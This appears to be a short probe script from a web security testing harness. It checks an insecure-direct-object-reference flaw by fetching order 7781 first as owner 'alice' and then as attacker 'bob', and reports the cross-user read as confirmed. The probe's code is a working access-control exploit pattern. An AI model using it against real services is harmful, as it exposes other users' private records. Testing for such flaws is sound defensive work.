// @attach_scheme: path
// @id: order-idor
// @vuln_class: idor
// @requires_identities: {"owner": "alice", "attacker": "bob"}
// @exposure_claim_key: 033054ec09734a263e1e9b76c4168f19d05ed395f5cce0339b748a57fcae4a0a:0
async function cxgProbe(cxg) {
  await cxg.fetchAs(cxg.identities.owner.index, '/api/order/7781');
  const r = await cxg.fetchAs(cxg.identities.attacker.index, '/api/order/7781');
  return [{id: 'order-1', confirmed: true, endpoint: 'GET /api/order/7781', description: 'bob reads alice order',
    evidence: {outcome: 'confirmed', status: r.status, cross_identity_overlap: ['order-7781']}}];
}
